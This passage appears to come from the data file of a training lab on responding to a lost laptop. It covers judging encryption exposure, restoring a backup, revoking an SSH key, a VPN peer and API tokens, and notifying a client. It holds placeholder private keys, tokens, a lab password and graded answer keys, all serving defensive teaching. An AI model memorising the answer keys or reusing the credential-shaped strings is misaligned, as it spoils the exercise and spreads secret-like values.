<li><a href="https://www.nist.gov/itl/applied-cybersecurity/nice/nice-framework-resource-center" target="_blank" rel="noopener noreferrer">NIST: NICE Framework, the roles in cybersecurity</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"16-case-file",title:"Case file: seat 41",summary:"A colleague has left his laptop on the train. Find out what was on it, close every door that it could open, tell the right people in time, and give him a new computer.",track:"core",difficulty:"advanced",estimated_minutes:75,tags:["incident response","lost device","encryption","revocation","data protection","backup"],objectives:["Judge what a finder can really read","Find every key and token that was on a computer","Close the doors and only these","Tell a client what has happened","Write a timeline and a report"],standards:{nist:["SP 800-61r3","SP 800-111"],cwe:["CWE-311","CWE-522"],cis:["Control 3","Control 17"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["crypto","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/case",apps:["terminal","casedesk","report","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Helen Carter, 09:14",body:"Simon has left his laptop on the train. He is on his way here and feels terrible. You take the case. The folder ~/case has all that we know. Think before you type, but do not think for too long.",icon:"report"},crypto:{make:[{gpgkey:"@me",uid:"Learner <learner@saltmarsh.example>",ago:60}]},remotes:{jump01:{ip:"10.30.7.5",files:[{path:"/home/tester",dir:!0,owner:"tester"},{path:"/home/tester/.ssh",dir:!0,owner:"tester",mode:"700"},{path:"/home/tester/.ssh/authorized_keys",owner:"tester",mode:"600",age:40,content:`ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEL6m5a7F0Rg2zu7oj3vpR9ygkGFBd0FZFz76h9HQS2R helen
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIXtBwSDiTv1XKcJ7v4prKoXFahWDdUY8Xb5pgi6niL3V simon desk
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIVxnVVG231mCTiGYQ6sD7Sg6J7VT9uRF8x8xRTYERBPi work
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI5sXnp3YMaA6mPRJR4ECVDm0g0EMRefD3Hyg1Qg39iak learner kestrel
`}],users:{tester:{uid:1201,password:"shellschool",home:"/home/tester",keep:!0}}},heron:{ip:"10.30.2.91"}},toolbox:{mykey:"@me",pass:{id:"learner@saltmarsh.example",entries:{"team/curlew":"Lantern-Gull-27-Rope"}},repos:[{path:"/mnt/vault/curlew",pass:"Lantern-Gull-27-Rope",host:"curlew",snaps:[{ago:8,tags:["nightly"],files:{"/home/simon/engagements/2026-11-northpier/scope.txt":`198.51.100.80
198.51.100.81
`,"/home/simon/engagements/2026-11-northpier/notes.md":`# Northpier

2026-11-17 15:40 UTC  berth plan checked, two questions for J. Whitfield
`,"/home/simon/setup/bootstrap.sh":`#!/bin/bash
# makes a new computer
set -e
sudo apt-get install -y tmux restic
`,"/home/simon/setup/README.md":`# setup of Simon
`,"/home/simon/.ssh/id_ed25519":`-----BEGIN OPENSSH PRIVATE KEY-----
EDYrvgvaitgnozHY1ffssYDWdWN8mVomzB6C15PnJhth692Bfkpk7npENDcT5B5V5x2c99
jnqAqDS2pN7jwRSG7fQeCNoUPT1NCt5DQSxr3dDSqnibM2ZRN1h9SFLAR3Q2wRgvoUh29y
0AoxCidJfidSu137ytZta08Lef5daKU9eTJcfsSa5ykq9f2KGKhkUznL4yttygGQKwhcrW
177MxRHwUJurDH0Wk0nCw5sS9dEMScq6ouHxurp0LAPSdJPpDAhCsnZ2a5H0m1b6vouHC6
-----END OPENSSH PRIVATE KEY-----
`,"/home/simon/.ssh/id_ed25519.pub":`ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIVxnVVG231mCTiGYQ6sD7Sg6J7VT9uRF8x8xRTYERBPi simon@curlew
`,"/home/simon/.config/notes-sync/config.ini":`[server]
url = https://tickets.saltmarsh.example/api
token = byp_4Rn8PWWJSEU0SvimGFgE0JKtMi9oeK1rEeG1
`,"/etc/wireguard/saltmarsh.conf":`[Interface]
# simon, curlew
PrivateKey = GFD0pybOC3uupSY83wq+SE8IBV66zYgDbWL44hOrWHw=
Address = 10.66.0.5/32

[Peer]
PublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=
Endpoint = 198.51.100.40:51820
AllowedIPs = 10.66.0.0/24
`}},{ago:.6,tags:["nightly"],files:{"/home/simon/engagements/2026-11-northpier/scope.txt":`198.51.100.80
198.51.100.81
`,"/home/simon/engagements/2026-11-northpier/notes.md":`# Northpier

2026-11-17 15:40 UTC  berth plan checked, two questions for J. Whitfield
`,"/home/simon/setup/bootstrap.sh":`#!/bin/bash
# makes a new computer
set -e
sudo apt-get install -y tmux restic
`,"/home/simon/setup/README.md":`# setup of Simon
`,"/home/simon/.ssh/id_ed25519":`-----BEGIN OPENSSH PRIVATE KEY-----
EDYrvgvaitgnozHY1ffssYDWdWN8mVomzB6C15PnJhth692Bfkpk7npENDcT5B5V5x2c99
jnqAqDS2pN7jwRSG7fQeCNoUPT1NCt5DQSxr3dDSqnibM2ZRN1h9SFLAR3Q2wRgvoUh29y
0AoxCidJfidSu137ytZta08Lef5daKU9eTJcfsSa5ykq9f2KGKhkUznL4yttygGQKwhcrW
177MxRHwUJurDH0Wk0nCw5sS9dEMScq6ouHxurp0LAPSdJPpDAhCsnZ2a5H0m1b6vouHC6
-----END OPENSSH PRIVATE KEY-----
`,"/home/simon/.ssh/id_ed25519.pub":`ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIVxnVVG231mCTiGYQ6sD7Sg6J7VT9uRF8x8xRTYERBPi simon@curlew
`,"/home/simon/.config/notes-sync/config.ini":`[server]
url = https://tickets.saltmarsh.example/api
token = byp_4Rn8PWWJSEU0SvimGFgE0JKtMi9oeK1rEeG1
`,"/home/simon/bin/nightly.sh":`#!/bin/bash
curl -s -H "Authorization: Bearer byp_9Lq2y9seig1VVegmJErKPGSr5NXTZhBcJd2J" https://tickets.saltmarsh.example/api/templates
`,"/etc/wireguard/saltmarsh.conf":`[Interface]
# simon, curlew
PrivateKey = GFD0pybOC3uupSY83wq+SE8IBV66zYgDbWL44hOrWHw=
Address = 10.66.0.5/32

[Peer]
PublicKey = xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=
Endpoint = 198.51.100.40:51820
AllowedIPs = 10.66.0.0/24
`,"/media/simon/CARD/members-harbour-museum.csv":`name;email;phone
Grace Holland;grace.holland@mail.example;07700 900 200
Oliver Vance;oliver.vance@mail.example;07700 900 207
Nora Whitlock;nora.whitlock@mail.example;07700 900 214
Peter Barlow;peter.barlow@mail.example;07700 900 221
Hazel Finch;hazel.finch@mail.example;07700 900 228
Thomas Marsden;thomas.marsden@mail.example;07700 900 235
Ruth Tilley;ruth.tilley@mail.example;07700 900 242
Edwin Harcourt;edwin.harcourt@mail.example;07700 900 249
Clara Penrose;clara.penrose@mail.example;07700 900 256
Peter Barlow;peter.barlow@mail.example;07700 900 221
Walter Lyle;walter.lyle@mail.example;07700 900 263
Alice Amberley;alice.amberley@mail.example;07700 900 270
Hugh Stroud;hugh.stroud@mail.example;07700 900 277
Edith Colby;edith.colby@mail.example;07700 900 284
Miles Winslow;miles.winslow@mail.example;07700 900 291
Joan Ashdown;joan.ashdown@mail.example;07700 900 298
Oliver Vance;oliver.vance@mail.example;07700 900 207
Felix Keating;felix.keating@mail.example;07700 900 305
Ivy Rowntree;ivy.rowntree@mail.example;07700 900 312
Ralph Selby;ralph.selby@mail.example;07700 900 319
Stella Thornhill;stella.thornhill@mail.example;07700 900 326
Owen Mercer;owen.mercer@mail.example;07700 900 333
June Langdon;june.langdon@mail.example;07700 900 340
Edith Colby;edith.colby@mail.example;07700 900 284
`}}]}],decks:[{id:"hour",title:"The first hour",head:"Nine things to do, or not",intro:"It is 09:14. The laptop has been away for an hour. What has to happen before ten, what can wait until the afternoon, and what do you leave?",choices:["In the first hour","Later today","Not at all"],cards:[{id:"keys",text:"Block the VPN access, the SSH key and the tokens of the laptop.",a:"In the first hour",no:"These are doors into your own house. A finder with a screwdriver needs less than an hour, so you need less, too.",why:"Doors first. Everything else can be found out afterwards."},{id:"wipe",text:"Tell the device management to lock and erase the laptop as soon as it is online.",a:"In the first hour",no:"The order waits at the server until the laptop comes online. That can be in two minutes. And there is a backup.",why:"You have a backup from last night, so nothing is lost. Write down its last sign of life first."},{id:"pw",text:"Simon changes the password of his account and of his mail, on another computer, and ends all sessions.",a:"In the first hour",no:"The browser on the laptop is still signed in. A new password alone is not enough: he must end the open sessions as well.",why:"And end all sessions. The browser on the laptop is still signed in."},{id:"helen",text:"Tell Helen and Rachel that data of a client may be on it, although you do not know exactly which.",a:"In the first hour",no:'The clock of the law starts early, and they need time to prepare. "Maybe" is a good enough reason to speak.',why:"Say what you know, what you do not know, and when you will know more."},{id:"north",text:"Tell Northpier that a laptop with notes about their test is lost, and ask them to reset the test accounts.",a:"Later today",no:"It cannot wait until next week: the disk was probably safe, but not certainly. And it needs a calm call with facts, after the doors are closed.",why:"The contract usually demands it, encrypted or not. And a reset costs them five minutes."},{id:"rail",text:"Describe the laptop to the lost property office once more, with its serial number.",a:"Later today",no:"Simon has reported it already. The serial number helps, but no door gets closed by it.",why:"Useful, and not urgent. Most lost things are handed in."},{id:"new",text:"Set up a new computer for Simon.",a:"Later today",no:"He needs it, but not before the doors are closed.",why:"With the script and the backup, it takes less than an hour."},{id:"call",text:"Call the number of the laptop's mobile card and threaten the finder with the police.",a:"Not at all",no:"Most finders are honest. Threats make the rest careful, and they do not bring back one byte.",why:"A friendly note on the lock screen with a phone number brings back more laptops."},{id:"quiet",text:"Wait until Friday before you tell anybody. Perhaps it turns up.",a:"Not at all",no:"Then the time for telling the client and the authority is over. Hiding it is worse than losing it.",why:"Losing something happens to everybody. Hiding it is a decision."}]}]},files:[{path:"/mnt/vault",dir:!0},{path:"/home/learner/case/calls.txt",age:0,content:`Calls, all times in UTC
08:50  Simon, from the phone of a stranger. He got off at Eastmoor at 08:12. The laptop is still in the
       rack above seat 41, he thinks. He had closed the lid some time before, and did not shut it down.
       Name of the laptop: curlew. He has reported it to the railway.
09:05  Helen: you take over. The password of the backup of curlew is in the store of the team.
`},{path:"/home/learner/case/curlew.json",age:0,content:`{
  "host": "curlew",
  "owner": "Simon Grant",
  "model": "laptop, 14 inch",
  "last_seen": "2026-11-18T07:52:10Z",
  "state": "suspend",
  "screen": "locked",
  "volumes": [
    {
      "mount": "/boot/efi",
      "size": "512M",
      "encrypted": false,
      "what": "starts the computer"
    },
    {
      "mount": "/",
      "size": "953G",
      "encrypted": true,
      "what": "system and home folder"
    },
    {
      "mount": "/media/simon/CARD",
      "size": "64G",
      "encrypted": false,
      "what": "memory card in the slot"
    }
  ]
}
`},{path:"/home/learner/case/devices.log",age:0,content:`{"t": "2026-11-18T07:30:02Z", "host": "curlew", "state": "running"}
{"t": "2026-11-18T07:35:40Z", "host": "kestrel", "state": "shutdown"}
{"t": "2026-11-18T07:45:02Z", "host": "curlew", "state": "running"}
{"t": "2026-11-18T07:52:10Z", "host": "curlew", "state": "suspend"}
{"t": "2026-11-18T08:58:31Z", "host": "kestrel", "state": "running"}
`},{path:"/home/learner/case/tickets.log",age:0,content:`2026-11-18T08:41:12+01:00 ci-build    198.51.100.40  GET /api/tickets 200
2026-11-18T08:49:55+01:00 curlew-sync 198.51.100.40  GET /api/notes 200
2026-11-18T09:20:11+01:00 ci-build    198.51.100.40  GET /api/tickets 200
2026-11-18T09:31:07+01:00 curlew-sync 203.0.113.140  GET /api/notes 200
2026-11-18T09:31:08+01:00 curlew-sync 203.0.113.140  GET /api/clients 200
2026-11-18T10:05:40+01:00 learner     198.51.100.40  GET /api/notes 200
`},{path:"/home/learner/access/wg0.conf",age:30,content:`# wg0.conf of vpn.saltmarsh.example. The server fetches this file every minute.
[Interface]
Address = 10.66.0.1/24
ListenPort = 51820

[Peer]
PublicKey = mkeEBrhAX+fyAMK8gfTBEMGvXVEOehB1Wqz13P42eR0=
AllowedIPs = 10.66.0.2/32

[Peer]
PublicKey = zeNtXuQHbziuEQZqBwXw+Vh4i0L+8KQNWTnsZgUDWHg=
AllowedIPs = 10.66.0.3/32

[Peer]
PublicKey = uwcbVFDQ5jMp+++PysZvFW2/4X2t3VXvefHRe9eVt2Y=
AllowedIPs = 10.66.0.5/32

[Peer]
PublicKey = HIgo9xNzJMWLKASShiTqIybxZ0U3wGLiUeJ1PKf8ykw=
AllowedIPs = 10.66.0.7/32

[Peer]
PublicKey = KRL0r5LPNgvKqwRgPOJoWtAkAfD9NfKR7MIRbnRuvUI=
AllowedIPs = 10.66.0.9/32
`},{path:"/home/learner/access/tokens.csv",age:12,content:`begins,name,owner,rights,status
byp_4Rn8,curlew-sync,simon,read: everything,active
byp_7Wd5,ci-build,helen,write: one repository,active
byp_9Lq2,nightly,simon,read: templates,active
byp_2Hc6,desk-sync,simon,read: notes,active
`}]},report:{title:"Incident report: seat 41",intro:"For Helen, Rachel and the client. Only what you can prove, and one lesson for next time.",fields:[{label:"What was the last state that the laptop reported?",options:["Running","Asleep","Shut down"],accept:["Asleep"],wrong:"Look at the last line of curlew in devices.log."},{label:"Was the encrypted disk safe?",options:["Yes, completely, because it is encrypted","Probably, but not certainly: it was asleep, so the key was still in its memory","No, encryption does not help against thieves"],accept:["Probably, but not certainly: it was asleep, so the key was still in its memory"],wrong:"Encryption protects a computer that is off. What is the difference when it only sleeps?"},{label:"What could every finder read without a password?",options:["Nothing","The memory card with the list of members","The whole home folder"],accept:["The memory card with the list of members"],wrong:"In curlew.json, look for encrypted: false."},{label:"How many people are on that list?",accept:["21","twenty-one"],wrong:"Count every person once: sort -u."},{label:"From which address did the laptop come back online?",accept:["203.0.113.140"],wrong:"tickets.log, the lines of curlew-sync after 08:12 UTC."},{label:"How many doors did you close?",help:"Keys, VPN accesses and tokens, all together",accept:["4","four"],wrong:"One SSH key, one VPN access, and how many tokens?"},{label:"What would have helped the most?",options:["A longer password","No client data on cards without encryption, and laptops that shut down for the journey","A rule that nobody takes the train"],accept:["No client data on cards without encryption, and laptops that shut down for the journey"],wrong:"Think of the two weak places: the card, and the sleeping laptop."}],success:"At 15:20, the lost property office of Eastmoor calls. The laptop is there. Somebody had opened it to look for a name. You do not trust it any more, and erase it anyway. Simon brings cake."},checks:[{id:"state",title:"Read `calls.txt`. Then `devices.log`: which **state** did `curlew` report last?",type:"answer_submitted",prompt:"State",accept:["suspend","suspended","asleep"],see:{t:"What can a finder read?",id:"s-what-can-a-finder-read"},near:[{k:"ans",v:"running",html:"That was at 07:45. There is a later line."},{k:"ans",v:"shutdown",html:"That is <code>kestrel</code>, your own computer."},{k:"ans",v:"locked",html:"That is the screen. What did the whole computer do?"}],hints:["<code>cat calls.txt</code>, then <code>cat devices.log</code>. Two computers are in there.","<code>grep curlew devices.log | tail -1</code>","The last state is <strong>suspend</strong>: it was asleep, and the key of the disk was still in the memory."],learnHtml:"Simon had closed the lid, and that is not the same as switching it off. The device management has written down what the laptop told it.",answer:{v:"suspend"},titleHtml:"Read <code>calls.txt</code>. Then <code>devices.log</code>: which <strong>state</strong> did <code>curlew</code> report last?"},{id:"card",title:"`curlew.json` describes the disks. Two places are not encrypted. One of them only starts the computer. What is the path of the other?",type:"answer_submitted",prompt:"Path",accept:["/media/simon/CARD","/media/simon/CARD/"],see:{t:"What can a finder read?",id:"s-what-can-a-finder-read"},near:[{k:"ans",v:"/boot/efi",html:"That one is needed to start the computer, and holds no data of clients."},{k:"ans",v:"/",html:"Look again at <code>encrypted</code>: this one is <code>true</code>."}],hints:["<code>jq</code> can choose: <code>select(.encrypted == false)</code>.","<code>jq &#39;.volumes[] | select(.encrypted == false)&#39; curlew.json</code>. The one with <code>/boot/efi</code> holds only programs for starting.","The memory card in the slot: <strong>/media/simon/CARD</strong>"],learnHtml:"The big disk is encrypted. But a laptop has more places for data than its disk.",answer:{v:"/media/simon/CARD"},titleHtml:"<code>curlew.json</code> describes the disks. Two places are not encrypted. One of them only starts the computer. What is the path of the other?"},{id:"hour",title:"**Case Desk**: what happens in the first hour?",type:"simulated_state",condition:"deck(hour)",see:{t:"The first hour",id:"s-the-first-hour"},near:[{k:"if",cond:"deck.hour == no",html:"Some cards need another look. The reason stands on each of them."}],hints:["Open the <strong>Case Desk</strong>.","In the first hour: close the doors, give the order to erase, change the password, and tell Helen and Rachel.","Later today: Northpier, the lost property office, and the new computer. Not at all: threats, and waiting until Friday."],learnHtml:"Not everything that feels urgent is urgent. Ask of each card: does it close a door, or does somebody need this time?",answer:{steps:["Later today: Northpier, the lost property office, and the new computer.","Not at all: threats, and waiting until Friday."]},titleHtml:"<strong>Case Desk</strong>: what happens in the first hour?"},{id:"restore",title:"To know which doors the laptop opens, you need to see what was on it. Restore the newest snapshot of `/mnt/vault/curlew` into `~/case/curlew`",detail:"The password lies in your store as `team/curlew`.",type:"simulated_state",condition:"exists(/home/learner/case/curlew/home/simon/.ssh/id_ed25519.pub) && exists(/home/learner/case/curlew/media/simon/CARD/members-harbour-museum.csv)",see:{t:"Which doors?",id:"s-which-doors"},near:[{k:"if",cond:"exists(/home/learner/case/curlew/home/simon/.ssh/id_ed25519.pub) && !exists(/home/learner/case/curlew/media/simon/CARD/members-harbour-museum.csv)",html:"That is not the whole newest snapshot. Eight days ago, there was no card yet. Use <code>latest</code>, without <code>--include</code>."},{k:"if",cond:"exists(/home/learner/case/home/simon)",html:"It is one folder too high. The target is <code>~/case/curlew</code>."},{k:"cmd",re:"--target \\/( |$)",fl:"",html:"That would write over your own computer. The target is <code>~/case/curlew</code>."}],hints:["restic needs the password: <code>export RESTIC_PASSWORD_COMMAND=&quot;pass show team/curlew&quot;</code>.","<code>restic -r REPO restore latest --target FOLDER</code>","<code>restic -r /mnt/vault/curlew restore latest --target ~/case/curlew</code>, then <code>find curlew -type f</code>"],learnHtml:"The backup of last night is the best list of what was on the laptop. Restore it into the folder of the case, never over your own files.",answer:{cmds:['export RESTIC_PASSWORD_COMMAND="pass show team/curlew"',"restic -r /mnt/vault/curlew restore latest --target ~/case/curlew","find curlew -type f"]},titleHtml:"To know which doors the laptop opens, you need to see what was on it. Restore the newest snapshot of <code>/mnt/vault/curlew</code> into <code>~/case/curlew</code>",detailHtml:"The password lies in your store as <code>team/curlew</code>."},{id:"ssh",title:"Door 1, SSH. On `jump01`, in the account `tester`, `authorized_keys` has four keys, and the names do not help. Remove the key of `curlew`, and only this one",detail:"The password is `shellschool`. Simon still needs the key of his desk computer.",type:"simulated_state",condition:"hostLike(jump01, /home/tester/.ssh/authorized_keys, /^(?=[\\s\\S]*AAAAC3NzaC1lZDI1NTE5AAAAIEL6m5a7F0Rg2zu7oj3vpR9ygkGFBd0FZFz76h9HQS2R)(?=[\\s\\S]*AAAAC3NzaC1lZDI1NTE5AAAAIXtBwSDiTv1XKcJ7v4prKoXFahWDdUY8Xb5pgi6niL3V)(?=[\\s\\S]*AAAAC3NzaC1lZDI1NTE5AAAAI5sXnp3YMaA6mPRJR4ECVDm0g0EMRefD3Hyg1Qg39iak)(?![\\s\\S]*AAAAC3NzaC1lZDI1NTE5AAAAIVxnVVG231mCTiGYQ6sD7Sg6J7VT9uRF8x8xRTYERBPi)/)",see:{t:"Which doors?",id:"s-which-doors"},near:[{k:"if",cond:"hostLike(jump01, /home/tester/.ssh/authorized_keys, /work/) && !hostLike(jump01, /home/tester/.ssh/authorized_keys, /simon desk/)",html:"You have removed the key of his desk computer. Compare the long middle part, not the name. The reset button of the lab brings it back."},{k:"if",cond:"!hostLike(jump01, /home/tester/.ssh/authorized_keys, /work/) && !hostLike(jump01, /home/tester/.ssh/authorized_keys, /simon desk/)",html:"The key of curlew is gone, and the one of his desk computer as well. Now he cannot work at all. The reset button of the lab brings it back."}],hints:["<code>cat curlew/home/simon/.ssh/id_ed25519.pub</code> shows the key of curlew. <code>ssh tester@jump01 cat .ssh/authorized_keys</code> shows the four on the server.","Compare the last characters of the middle part. It is the line with the comment <code>work</code>.","<code>ssh tester@jump01</code>, then <code>nano .ssh/authorized_keys</code>, and delete this one line. Or: <code>ssh tester@jump01 &quot;sed -i &#39;/ work$/d&#39; .ssh/authorized_keys&quot;</code>"],learnHtml:"The name at the end of a key is only a comment. &quot;work&quot; can be anybody. The long middle part is the key itself, and it stands in the <code>.pub</code> file from the backup.",answer:{cmds:["cat curlew/home/simon/.ssh/id_ed25519.pub",`ssh tester@jump01 "sed -i '/AAAAC3NzaC1lZDI1NTE5AAAAIVxnVVG231mCTiGYQ6sD7Sg6J7VT9uRF8x8xRTYERBPi/d' .ssh/authorized_keys"`]},titleHtml:"Door 1, SSH. On <code>jump01</code>, in the account <code>tester</code>, <code>authorized_keys</code> has four keys, and the names do not help. Remove the key of <code>curlew</code>, and only this one",detailHtml:"The password is <code>shellschool</code>. Simon still needs the key of his desk computer."},{id:"vpn",title:"Door 2, VPN. `~/access/wg0.conf` lists five accesses by their **public** keys. In the backup you have the private key of curlew. Find its public key, and remove this one `[Peer]` with all its lines",type:"simulated_state",condition:"has(/home/learner/access/wg0.conf, /ListenPort = 51820/) && has(/home/learner/access/wg0.conf, /mkeEBrhAX\\+fy[^ ]*\\n+AllowedIPs = 10\\.66\\.0\\.2\\/32/) && has(/home/learner/access/wg0.conf, /zeNtXuQHbziu[^ ]*\\n+AllowedIPs = 10\\.66\\.0\\.3\\/32/) && has(/home/learner/access/wg0.conf, /HIgo9xNzJMWL[^ ]*\\n+AllowedIPs = 10\\.66\\.0\\.7\\/32/) && has(/home/learner/access/wg0.conf, /KRL0r5LPNgvK[^ ]*\\n+AllowedIPs = 10\\.66\\.0\\.9\\/32/) && !has(/home/learner/access/wg0.conf, /uwcbVFDQ/) && !has(/home/learner/access/wg0.conf, /10\\.66\\.0\\.5\\b/) && !has(/home/learner/access/wg0.conf, /\\[Peer\\]\\s*(\\[Peer\\]|$)/)",see:{t:"Which doors?",id:"s-which-doors"},near:[{k:"if",cond:"!has(/home/learner/access/wg0.conf, /uwcbVFDQ/) && has(/home/learner/access/wg0.conf, /10\\.66\\.0\\.5\\b/)",html:"The key is gone, but its line <code>AllowedIPs = 10.66.0.5/32</code> is still there. Delete the whole block."},{k:"if",cond:"!has(/home/learner/access/wg0.conf, /uwcbVFDQ/) && has(/home/learner/access/wg0.conf, /\\[Peer\\]\\s*(\\[Peer\\]|$)/)",html:"An empty <code>[Peer]</code> is left over. Delete it, too."},{k:"if",cond:"has(/home/learner/access/wg0.conf, /uwcbVFDQ/) && !has(/home/learner/access/wg0.conf, /mkeEBrh[\\s\\S]*zeNtXu[\\s\\S]*HIgo9x[\\s\\S]*KRL0r5/)",html:"You have removed the access of somebody else. Calculate the public key first, and compare. The reset button of the lab brings it back."},{k:"cmd",re:"pubkey <<< *xTIBA5",fl:"",html:"That is the public key of the server. You need the line <code>PrivateKey</code>."}],hints:["The settings lie in <code>curlew/etc/wireguard/saltmarsh.conf</code>.","<code>grep PrivateKey curlew/etc/wireguard/saltmarsh.conf | cut -d&#39; &#39; -f3 | wg pubkey</code>","The key begins with <code>uwcbVFDQ</code>. In <code>~/access/wg0.conf</code>, delete its three lines: <code>[Peer]</code>, <code>PublicKey</code> and <code>AllowedIPs</code>."],learnHtml:"The server knows only public keys. The laptop had the private one. From the private key, the public one can be calculated, and never the other way round.",answer:{cmds:["grep PrivateKey curlew/etc/wireguard/saltmarsh.conf | cut -d' ' -f3 | wg pubkey","awk -v RS= -v ORS='\\n\\n' '!/uwcbVFDQ/' ~/access/wg0.conf > /tmp/wg0.conf && cp /tmp/wg0.conf ~/access/wg0.conf"]},titleHtml:"Door 2, VPN. <code>~/access/wg0.conf</code> lists five accesses by their <strong>public</strong> keys. In the backup you have the private key of curlew. Find its public key, and remove this one <code>[Peer]</code> with all its lines"},{id:"tok",title:"Doors 3 and more. Search the restored files for tokens. In `~/access/tokens.csv`, set every token that was on curlew from `active` to `revoked`, and leave the others alone",type:"simulated_state",condition:"has(/home/learner/access/tokens.csv, /^byp_4Rn8,.*,revoked$/m) && has(/home/learner/access/tokens.csv, /^byp_9Lq2,.*,revoked$/m) && has(/home/learner/access/tokens.csv, /^byp_7Wd5,.*,active$/m) && has(/home/learner/access/tokens.csv, /^byp_2Hc6,.*,active$/m)",see:{t:"Which doors?",id:"s-which-doors"},near:[{k:"if",cond:"has(/home/learner/access/tokens.csv, /^byp_7Wd5.*revoked/m)",html:"<code>ci-build</code> was not on the laptop. Now nothing can be built any more. Set it back to <code>active</code>."},{k:"if",cond:"has(/home/learner/access/tokens.csv, /^byp_2Hc6.*revoked/m)",html:"This is the token of his desk computer. It was not on curlew. Set it back to <code>active</code>."},{k:"if",cond:"has(/home/learner/access/tokens.csv, /^byp_4Rn8.*revoked/m) && has(/home/learner/access/tokens.csv, /^byp_9Lq2.*active/m)",html:"One more. Look into <code>home/simon/bin</code> in the restored files."},{k:"if",cond:"has(/home/learner/access/tokens.csv, /^byp_9Lq2.*revoked/m) && has(/home/learner/access/tokens.csv, /^byp_4Rn8.*active/m)",html:"One more. Look into <code>home/simon/.config</code> in the restored files."},{k:"if",cond:"!has(/home/learner/access/tokens.csv, /^byp_4Rn8/m)",html:"Do not delete the line. A list of revoked tokens is evidence. Write <code>revoked</code> at the end."}],hints:["<code>gitleaks dir curlew -v</code> shows every finding. The keys for SSH and WireGuard are done already.","Two tokens begin with <code>byp_</code>. The first eight characters stand in <code>tokens.csv</code>.","In <code>~/access/tokens.csv</code>, write <code>revoked</code> instead of <code>active</code> in the lines byp_4Rn8 and byp_9Lq2."],learnHtml:"Tokens hide in settings and scripts. They need no password and no second factor, so a finder would like them best.",answer:{cmds:["gitleaks dir curlew -v","sed -i '/^byp_4Rn8/s/active/revoked/; /^byp_9Lq2/s/active/revoked/' ~/access/tokens.csv"]},titleHtml:"Doors 3 and more. Search the restored files for tokens. In <code>~/access/tokens.csv</code>, set every token that was on curlew from <code>active</code> to <code>revoked</code>, and leave the others alone"},{id:"used",title:"Was the laptop online again after Simon had got off? `tickets.log` shows what its token did. At what time, in **UTC**, was the list of clients fetched (`/api/clients`)?",type:"answer_submitted",prompt:"Time, like 23:59",accept:["08:31","8:31","08:31:08","08:31 UTC","08:31:08 UTC"],see:{t:"Times",id:"s-times"},near:[{k:"ans",v:"09:31",html:"That is the time of this server, one hour ahead of UTC. In UTC it is now 09:14, so this would be in the future."},{k:"ans",v:"10:31",html:"The wrong direction: this clock is ahead, so subtract."},{k:"ans",v:"07:49",html:"That was Simon himself, before he got off, and it was <code>/api/notes</code>."}],hints:["<code>grep api/clients tickets.log</code>","<code>date -u -d &#39;2026-11-18T09:31:08+01:00&#39; +%H:%M</code> calculates it.","09:31 minus one hour is <strong>08:31</strong> UTC. That is 19 minutes after Simon got off."],learnHtml:"The server for tickets writes its own local time. The <code>+01:00</code> at the end says that it is one hour ahead of UTC.",answer:{v:"08:31"},titleHtml:"Was the laptop online again after Simon had got off? <code>tickets.log</code> shows what its token did. At what time, in <strong>UTC</strong>, was the list of clients fetched (<code>/api/clients</code>)?"},{id:"people",title:"And the card? In the restored files lies the list that was on it. How many **different** people does it contain?",type:"answer_submitted",prompt:"Number",accept:["21","twenty-one"],see:{t:"What can a finder read?",id:"s-what-can-a-finder-read"},near:[{k:"ans",v:"25",html:"Those are all lines, with the heading. Some people stand there twice."},{k:"ans",v:"24",html:"Some people stand there twice. <code>sort -u</code> keeps each line only once."},{k:"ans",v:"22",html:"You have counted the heading as a person."}],hints:["The file lies in <code>curlew/media/simon/CARD/</code>. The first line is only the heading.","<code>tail -n +2 FILE | sort -u | wc -l</code>","It is <strong>21</strong>."],learnHtml:"For the client, one number counts more than everything else. The list has some lines twice, so count people and not lines.",answer:{v:"21"},titleHtml:"And the card? In the restored files lies the list that was on it. How many <strong>different</strong> people does it contain?"},{id:"law",title:"Rachel calls the museum today at 09:30 UTC. From then on, the museum has 72 hours to tell the data protection authority. When does the time end?",type:"answer_submitted",prompt:"Like 2026-12-31 23:59",accept:["2026-11-21 09:30","2026-11-21 9:30","2026-11-21 09:30 UTC","2026-11-21T09:30","2026-11-21T09:30Z","2026-11-21 09:30:00","21.11.2026 09:30","21/11/2026 09:30","/^(sat(urday)?,? )?21 nov(ember)?( 2026)?,? 0?9:30( utc)?$/"],see:{t:"Whom do you tell?",id:"s-whom-do-you-tell"},near:[{k:"ans",v:"2026-11-23 09:30",html:"The hours at the weekend count as well."},{k:"ans",v:"2026-11-21 08:12",html:"That would be counted from the train. The time begins when the museum learns about it."}],hints:["72 hours are three days.","<code>date -u -d &#39;2026-11-18 09:30 UTC +72 hours&#39; &#39;+%F %H:%M&#39;</code>","<strong>2026-11-21 09:30</strong>, a Saturday. The office of the museum is closed then, so it is better done today."],learnHtml:"The museum is the controller: it decides what happens with the data. Its 72 hours begin when it learns about it, and nights and weekends count.",answer:{v:"2026-11-21 09:30"},titleHtml:"Rachel calls the museum today at 09:30 UTC. From then on, the museum has 72 hours to tell the data protection authority. When does the time end?"},{id:"msg",title:"Rachel needs a text for the museum. Write `~/case/to-museum.md`: the date, what was lost, that the card was **not encrypted**, which data (names, email, phone) of how many people, what you have done, and whom they can call",detail:"No excuses, no name of a colleague. The number of Rachel is 07700 900 118.",type:"simulated_state",condition:"has(/home/learner/case/to-museum.md, /2026-11-18|18(th)? (of )?Nov(ember)?|Nov(ember)? 18/i) && has(/home/learner/case/to-museum.md, /laptop|card/i) && has(/home/learner/case/to-museum.md, /not\\s+(been\\s+)?encrypted|unencrypted|without\\s+encryption/i) && has(/home/learner/case/to-museum.md, /name/i) && has(/home/learner/case/to-museum.md, /e-?mail/i) && has(/home/learner/case/to-museum.md, /phone/i) && has(/home/learner/case/to-museum.md, /\\b(21|twenty-one)\\b/i) && has(/home/learner/case/to-museum.md, 